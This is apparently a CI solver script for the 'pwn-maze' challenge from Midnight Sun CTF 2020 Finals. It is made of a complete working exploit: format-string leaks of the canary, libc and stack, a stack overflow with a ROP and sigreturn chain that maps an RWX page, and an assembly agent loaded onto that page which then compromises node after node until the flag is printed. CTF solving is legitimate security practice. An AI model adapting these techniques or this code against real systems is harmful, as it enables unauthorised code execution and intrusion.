#!/usr/bin/env python3
"""CI solver for pwn-maze (Midnight Sun CTF 2020 Finals).

The service is 16 processes in a random 4x4 spanning-tree "maze", joined by
socketpairs. Only the entrance node talks to the player and only the exit
node may open the flag (per-node seccomp); nothing forwards between nodes.

Every node reads 1024 bytes into a 512-byte stack buffer and echoes format
strings (SHOUT), so each node can be exploited the same way:

  1. leak canary / return address / libc / stack with one SHOUT;
  2. overflow with a harmless command, restoring the canary and planting a
     ROP chain, but with the node still looping;
  3. a second SHOUT whose format string is "%46$n" with a pointer (placed in
     our own buffer) to the node's `is_running` loop flag. That ends the
     loop WITHOUT the `ESCAPE` command, which would close the tunnel the
     command arrived on. The node returns into the ROP chain with all of its
     tunnels intact;
  4. ROP: rt_sigreturn is allowed by the filter, so SROP mmap()s an RWX page
     at 0x10000 and a read() loads a small agent onto it.

The agent is controlled over the tunnel it was exploited from and can write
to any of the node's fds and collect the reply (commands are relayed through
the agents between the player and the target node). Starting from the
entrance, the solver leaks every unknown tunnel of every agent node: the
return address tells the node type (entrance / middle / exit), the canary
identifies the node. Middle nodes get exploited and become agents; when the
exit node shows up, it is sent "OPEN", which makes it print the flag.
"""
import glob
import re
import struct
import sys

from pwn import ELF, SigreturnFrame, asm, context, remote
from capstone import CS_ARCH_X86, CS_MODE_64, Cs

context(arch="amd64", os="linux")

# run_node frame: input[512] at rsp+0x120, canary at rsp+0x328, six saved
# registers, return address at rsp+0x368.
CANARY_OFF = 520
RET_OFF = 576
# Format-string slots (dprintf's stack args): run_node frame base is at 8*5.
IDX_CANARY, IDX_RBP, IDX_RET, IDX_LIBC = 106, 109, 114, 216
# &node_name (main's frame) minus run_node's frame base, for entrance and
# middle nodes; is_running lives at frame base + 0xc.
NODE_FRAME = 0x610
# Return addresses after `call run_node`, by node type.
RET_OFFSETS = {"entrance": 0x24D1, "middle": 0x28FF, "exit": 0x26F9}
LEAK = (
    b"SHOUT %106$016llx.%216$016llx.%114$016llx.%109$016llx\n"
)

# Agent -------------------------------------------------------------------
OP_W, OP_S, OP_R = 2, 1, 3  # opcodes are non-ASCII: leaked text never parses
HDR = struct.Struct("<BIIII")  # op, fd, first_ms, quiet_ms, len

CTRL_SLOT = b"\x41\xbf" + b"\xcc" * 4  # mov r15, imm32

AGENT = r"""
_start:
    mov r15d, 0xcccccccc           /* control fd (patched) */
    mov esp, 0x2d000
main:
    mov rsi, HDR
    mov rdx, 17
    call readn
    movzx eax, byte ptr [HDR]
    mov ebx, dword ptr [HDR+1]
    mov r8d, dword ptr [HDR+5]
    mov r9d, dword ptr [HDR+9]
    mov r12d, dword ptr [HDR+13]
    cmp eax, 2
    je cmd_w
    mov rsi, BUF
    mov rdx, r12
    test edx, edx
    jz 1f
    call readn
1:  mov rsi, BUF
    mov rdx, r12
    mov rdi, rbx
    call writen
    mov rsi, r8
    call select_wait
    test rax, rax
    jle reply_empty
    xor r12d, r12d
2:  mov rsi, BUF
    add rsi, r12
    mov rdx, 0x8000
    sub rdx, r12
    mov edi, ebx
    xor eax, eax
    syscall
    test rax, rax
    jle 3f
    add r12, rax
    cmp r12, 0x8000
    jae 3f
    mov rsi, r9
    call select_wait
    test rax, rax
    jg 2b
3:  mov byte ptr [HDR+4], 3
    mov [HDR+5], r12d
    mov rsi, HDR+4
    mov rdx, 5
    call write_ctrl
    test r12d, r12d
    jz main
    mov rsi, BUF
    mov rdx, r12
    call write_ctrl
    jmp main
reply_empty:
    mov byte ptr [HDR+4], 3
    mov dword ptr [HDR+5], 0
    mov rsi, HDR+4
    mov rdx, 5
    call write_ctrl
    jmp main
cmd_w:
    mov rsi, BUF
    mov rdx, r12
    test edx, edx
    jz 1f
    call readn
1:  mov rsi, BUF
    mov rdx, r12
    mov rdi, rbx
    call writen
    mov byte ptr [HDR+4], 2
    mov [HDR+5], eax
    mov rsi, HDR+4
    mov rdx, 5
    call write_ctrl
    jmp main

readn:                          /* (rsi buf, rdx len) exactly, from ctrl */
    test rdx, rdx
    jz 2f
1:  xor eax, eax
    mov rdi, r15
    syscall
    test rax, rax
    jle die
    add rsi, rax
    sub rdx, rax
    jnz 1b
2:  ret
writen:                         /* (rdi fd, rsi buf, rdx len) -> bytes */
    xor eax, eax
    test rdx, rdx
    jz 2f
    mov r10, rdx
1:  mov eax, 1
    syscall
    test rax, rax
    jle 2f
    add rsi, rax
    sub rdx, rax
    jnz 1b
2:  ret
write_ctrl:
    mov rdi, r15
    jmp writen
select_wait:                    /* (rbx fd, rsi ms) -> select() result */
    mov rax, FDSET
    mov ecx, 16
1:  mov qword ptr [rax], 0
    add rax, 8
    dec ecx
    jnz 1b
    bts qword ptr [FDSET], rbx
    mov eax, esi
    xor edx, edx
    mov ecx, 1000
    div ecx
    mov [TV], rax
    imul edx, edx, 1000
    mov [TV+8], rdx
    mov edi, ebx
    inc edi
    mov rsi, FDSET
    xor edx, edx
    xor r10d, r10d
    mov r8, TV
    mov eax, 82
    syscall
    ret
die:
    mov eax, 231
    xor edi, edi
    syscall
"""


def assemble_agent(ctrl_fd: int) -> bytes:
    """Assemble the agent, binding its scratch buffers to absolute addresses."""
    subs = {"HDR": 0x2F000, "BUF": 0x30000, "FDSET": 0x2E000, "TV": 0x2E100}
    src = re.sub(r"\b(HDR|BUF|FDSET|TV)\b", lambda m: f"{subs[m.group(1)]:#x}", AGENT)
    code = asm(src, vma=0x10000)
    at = code.index(CTRL_SLOT)
    code = code[:at] + b"\x41\xbf" + struct.pack("<I", ctrl_fd) + code[at + 6 :]
    assert len(code) < 0x4000
    return code


# Target binary and libc -----------------------------------------------------


def find_handout(name: str) -> str:
    hits = sorted(glob.glob(f"/handout/**/{name}", recursive=True))
    if not hits:
        raise SystemExit(f"{name} not found under /handout")
    return hits[0]


def find_bytes(elf: ELF, pattern: bytes) -> int:
    """First executable-segment address whose bytes are `pattern`."""
    for seg in elf.segments:
        if seg.header.p_type == "PT_LOAD" and seg.header.p_flags & 1:
            off = seg.data().find(pattern)
            if off != -1:
                return seg.header.p_vaddr + off
    raise SystemExit(f"gadget {pattern.hex()} not found")


def start_main_return(libc: ELF) -> int:
    """Where main returns to inside __libc_start_main: the call right before
    `mov edi, eax` (exit(main(argc, argv)))."""
    addr = int(libc.symbols["__libc_start_main"])
    insns = [(i.address, i.size, i.mnemonic, i.op_str) for i in Cs(CS_ARCH_X86, CS_MODE_64).disasm(libc.read(addr, 0x300), addr)]
    for cur, nxt in zip(insns, insns[1:]):
        if cur[2] == "call" and (nxt[2], nxt[3]) == ("mov", "edi, eax"):
            return cur[0] + cur[1]
    raise SystemExit("call to main not found in __libc_start_main")


class Target:
    def __init__(self) -> None:
        self.elf = ELF(find_handout("maze"), checksec=False)
        self.libc = ELF(find_handout("libc.so.6"), checksec=False)
        self.start_main_ret = start_main_return(self.libc)
        rop = self.elf
        self.bin_pop_rdi = find_bytes(rop, b"\x5f\xc3")
        self.bin_pop_rsi = find_bytes(rop, b"\x5e\xc3")
        self.libc_pop_rax = find_bytes(self.libc, b"\x58\xc3")
        self.libc_syscall = find_bytes(self.libc, b"\x0f\x05\xc3")
        self.libc_pop_rdx_rbx = find_bytes(self.libc, b"\x5a\x5b\xc3")


# Node interaction ------------------------------------------------------------


def parse_leak(reply: bytes, target: Target):
    """canary, libc base, return address, frame base -- or None."""
    marker = b"YOU HEAR AN ECHO\n"
    if marker not in reply:
        return None
    line = reply.split(marker, 1)[1].split(b"\n", 1)[0]
    parts = line.split(b".")
    if len(parts) != 4:
        return None
    try:
            canary, libc_ptr, ret, rbp = [int(p, 16) for p in parts]
    except ValueError:
        return None
    libc = libc_ptr - target.start_main_ret
    if libc & 0xFFF:
        raise SystemExit(f"libc pointer {libc_ptr:#x} is not page-aligned relative to libc")
    return canary, libc, ret, rbp - NODE_FRAME


def node_type(ret: int) -> str:
    for kind, off in RET_OFFSETS.items():
        if (ret - off) & 0xFFF == 0:
            return kind
    raise SystemExit(f"unknown return address {ret:#x}")


def overflow(target: Target, canary: int, prog: int, libc: int, frame: int, ctrl: int) -> bytes:
    """Message 1: harmless command, restored canary, ROP chain.

    Returns (frame_base, rsp) into the SROP stub so the chain can set rsp.
    """
    p = b"GO "
    p = p.ljust(CANARY_OFF, b"A")
    p += struct.pack("<Q", canary)
    p += b"B" * (RET_OFF - len(p))
    cont = frame + 0x120 + RET_OFF + 3 * 8 + 248  # after pop rax / 15 / syscall / frame
    rop = struct.pack("<QQQ", libc + target.libc_pop_rax, 15, libc + target.libc_syscall)
    frame_ = SigreturnFrame(kernel="amd64")
    frame_.rax, frame_.rdi, frame_.rsi, frame_.rdx = 9, 0x10000, 0x40000, 7
    frame_.r10, frame_.r8, frame_.r9 = 0x22, -1, 0
    frame_.rip, frame_.rsp = libc + target.libc_syscall, cont
    rop += bytes(frame_)
    rop += struct.pack(
        "<QQQQQQQQQQQ",
        libc + target.libc_pop_rax, 0,
        prog + target.bin_pop_rdi, ctrl,
        prog + target.bin_pop_rsi, 0x10000,
        libc + target.libc_pop_rdx_rbx, 0x40000, 0,
        libc + target.libc_syscall, 0x10000,
    )
    p += rop
    assert len(p) <= 1024, len(p)
    return p


def trigger(frame: int) -> bytes:
    """Message 2: "%46$n" with &is_running at buffer offset 40 (slot 46)."""
    p = b"SHOUT %46$n".ljust(40, b"\x00")
    p += struct.pack("<Q", frame + 0xC)
    return p


class Network:
    """Talks to the entrance agent; `hops` lists the fds from it to a node."""

    def __init__(self, target: Target, io, quiet=40):
        self.t = target
        self.io = io
        self.quiet = quiet

    def _send(self, hops, fd, data, op=OP_S):
        first = 1500 + 300 * len(hops)
        msg = HDR.pack(op, fd, first, self.quiet, len(data)) + data
        for fd in reversed(hops):
            msg = HDR.pack(OP_S, fd, first, self.quiet, len(msg)) + msg
        self.io.send(msg)
        reply = self.io.recvn(5)
        kind, n = reply[0], struct.unpack("<I", reply[1:])[0]
        body = self.io.recvn(n) if n else b""
        if kind != OP_R and kind != OP_W:
            raise SystemExit(f"unexpected agent reply {kind}")
        for _ in hops:
            if not body or body[0] != OP_R:
                break
            n = struct.unpack("<I", body[1:5])[0]
            body = body[5 : 5 + n]
        return body

    def shout(self, hops, fd):
        reply = self._send(hops, fd, LEAK)
        return parse_leak(reply, self.t)

    def exploit(self, hops, fd, ctrl_from_parent):
        canary, libc, ret, frame = self.shout(hops, fd)
        kind = node_type(ret)
        prog = ret - RET_OFFSETS[kind]
        self._send(hops, fd, overflow(self.t, canary, prog, libc, frame, ctrl_from_parent))
        self._send(hops, fd, trigger(frame))
        self._send(hops, fd, assemble_agent(ctrl_from_parent), op=OP_W)


def main() -> None:
    host, port = sys.argv[1], int(sys.argv[2])
    t = Target()
    io = remote(host, port)

    def shout_direct() -> bytes:
        io.recvuntil(b"YOU HEAR AN ECHO\n")
        return io.recvline()

    io.recvline_contains(b"YOU ARE IN A MAZE")
    io.send(LEAK)
    canary, libc, ret, frame = parse_leak(b"YOU HEAR AN ECHO\n" + shout_direct(), t)
    assert node_type(ret) == "entrance", hex(ret)
    prog = ret - RET_OFFSETS["entrance"]

    # The entrance is controlled straight over stdin (fd 0).
    io.send(overflow(t, canary, prog, libc, frame, 0))
    io.recvuntil(b"IT'S PITCH BLACK. YOU CAN'T GO FURTHER.\n")
    io.send(trigger(frame))
    io.recvuntil(b"YOU HEAR AN ECHO\n\n\n\n")
    io.send(assemble_agent(0))

    net = Network(t, io)
    known = {canary}
    queue = [[]]  # hops to each agent node
    while queue:
        hops = queue.pop(0)
        ctrl = hops[-1] if hops else 0
        for fd in range(3, 51):
            if fd == ctrl or fd == (ctrl ^ 1):
                continue
            leak = net.shout(hops, fd)
            if leak is None or leak[0] in known:
                continue
            canary, _, ret, _ = leak
            known.add(canary)
            if node_type(ret) == "exit":
                reply = net._send(hops, fd, b"OPEN\n")
                sys.stdout.write(reply.decode("latin1"))
                return
            net.exploit(hops, fd, fd ^ 1)
            queue.append(hops + [fd])
    raise SystemExit("exit node not found")


if __name__ == "__main__":
    main()
